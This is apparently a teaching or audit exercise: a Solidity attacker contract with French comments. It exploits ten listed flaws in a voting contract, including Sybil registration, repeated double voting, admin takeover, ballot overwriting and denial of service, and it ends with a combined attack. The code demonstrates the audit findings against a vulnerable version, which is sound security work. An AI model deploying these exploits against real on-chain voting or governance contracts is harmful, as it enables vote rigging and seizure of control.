// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

/// @notice Fonctions communes aux deux versions (vulnérable et sécurisée).
///         Le même attaquant peut donc viser l'une ou l'autre (étapes 2 et 4).
interface IDemosVote {
    function administrateur() external view returns (address);
    function totalVotes() external view returns (uint);
    function creerScrutin(string memory question, string[] memory options, uint dureeHeures)
        external;
    function cloturerScrutin() external;
    function prolongerVote(uint nouvellesHeures) external;
    function inscrireElecteur(address compte) external;
    function desinscrireElecteur(address compte) external;
    function voter(uint indexOption) external;
    function obtenirResultat(uint indexOption) external view returns (uint);
    function modifierAdministrateur(address nouveauAdmin) external;
    function annulerScrutin() external;
}

/// @title DemosVote_Attaquant — une fonction d'attaque par faille de l'audit
/// @notice À déployer depuis un compte quelconque (PAS l'administrateur).
///         Sur DemosVote_vulnerable.sol chaque attaque réussit ;
///         sur DemosVote_Securise.sol chaque attaque échoue (revert).
contract DemosVote_Attaquant {
    IDemosVote public cible;
    address public proprietaire;

    constructor(address adresseCible) {
        cible = IDemosVote(adresseCible);
        proprietaire = msg.sender;
    }

    // --------------------------------------------------------------
    // F1 — Inscription sans contrôle d'accès
    // Objectif : s'inscrire soi-même et inscrire des électeurs fantômes
    // (plusieurs adresses contrôlées par la même personne = attaque Sybil).
    // --------------------------------------------------------------
    function attaqueF1_inscriptionFrauduleuse(address[] calldata fantomes) external {
        cible.inscrireElecteur(address(this));
        for (uint i = 0; i < fantomes.length; i++) {
            cible.inscrireElecteur(fantomes[i]);
        }
    }

    // --------------------------------------------------------------
    // F2 — Prolongation sans contrôle
    // Objectif : garder le vote ouvert indéfiniment (ou le rouvrir après la fin),
    // ou au contraire le fermer tout de suite avec nouvellesHeures = 0.
    // --------------------------------------------------------------
    function attaqueF2_prolonger(uint nouvellesHeures) external {
        cible.prolongerVote(nouvellesHeures);
    }

    // --------------------------------------------------------------
    // F3 — Désinscription par n'importe qui, même après le vote
    // Objectif 1 (censure) : supprimer un électeur honnête avant qu'il vote.
    // --------------------------------------------------------------
    function attaqueF3_desinscrireVictime(address victime) external {
        cible.desinscrireElecteur(victime);
    }

    // Objectif 2 (double vote) : voter, s'effacer, se réinscrire, revoter.
    // Le premier vote reste compté alors que le dossier de l'électeur a disparu.
    function attaqueF3_voterEffacerRevoter(uint option, uint repetitions) external {
        cible.inscrireElecteur(address(this));
        for (uint i = 0; i < repetitions; i++) {
            cible.voter(option);
            cible.desinscrireElecteur(address(this));
            cible.inscrireElecteur(address(this));
        }
    }

    // --------------------------------------------------------------
    // F4 — La réinscription remet aVote à false
    // Objectif : voter N fois avec une seule adresse, sans même se désinscrire.
    // --------------------------------------------------------------
    function attaqueF4_doubleVote(uint option, uint repetitions) external {
        for (uint i = 0; i < repetitions; i++) {
            cible.inscrireElecteur(address(this)); // remet aVote = false
            cible.voter(option);
        }
    }

    // --------------------------------------------------------------
    // F5 — Création / écrasement du scrutin par n'importe qui
    // Objectif : remplacer la question et les options d'un vote en cours.
    // --------------------------------------------------------------
    function attaqueF5_ecraserScrutin(
        string calldata question,
        string[] calldata options,
        uint dureeHeures
    ) external {
        cible.creerScrutin(question, options, dureeHeures);
    }

    // --------------------------------------------------------------
    // F6 — Réinitialisation incomplète
    // Objectif : remettre les compteurs à zéro en recréant le scrutin avec
    // les mêmes options ; totalVotes, lui, n'est pas remis à zéro.
    // --------------------------------------------------------------
    function attaqueF6_effacerResultats(string calldata question, string[] calldata options)
        external
    {
        cible.creerScrutin(question, options, 1);
    }

    // --------------------------------------------------------------
    // F7 — Clôture anticipée par n'importe qui (et répétable)
    // Objectif : arrêter le vote au moment où son option est en tête.
    // --------------------------------------------------------------
    function attaqueF7_cloturerMaintenant() external {
        cible.cloturerScrutin();
    }

    // --------------------------------------------------------------
    // F8 — Annulation par n'importe qui
    // Objectif : bloquer le vote (déni de service).
    // --------------------------------------------------------------
    function attaqueF8_annuler() external {
        cible.annulerScrutin();
    }

    // --------------------------------------------------------------
    // F9 — Prise de l'administration
    // Objectif : devenir administrateur (ou envoyer le rôle sur address(0)).
    // --------------------------------------------------------------
    function attaqueF9_prendreAdmin() external {
        cible.modifierAdministrateur(address(this));
    }

    // --------------------------------------------------------------
    // F10 — Paramètres non validés
    // Objectif : créer un scrutin sans option ; cloturerScrutin() échoue
    // ensuite pour toujours (lecture de options[0] hors limites).
    // --------------------------------------------------------------
    function attaqueF10_scrutinVide() external {
        string[] memory aucune = new string[](0);
        cible.creerScrutin("", aucune, 0);
    }

    // --------------------------------------------------------------
    // Attaque combinée (démonstration à l'oral)
    // L'attaquant prend l'administration, s'inscrit, vote 5 fois pour son
    // option, prolonge le vote puis le clôture quand ça l'arrange.
    // --------------------------------------------------------------
    function attaqueCombinee(uint option) external {
        cible.modifierAdministrateur(address(this));
        for (uint i = 0; i < 5; i++) {
            cible.inscrireElecteur(address(this));
            cible.voter(option);
        }
        cible.prolongerVote(24);
        cible.cloturerScrutin();
    }
}
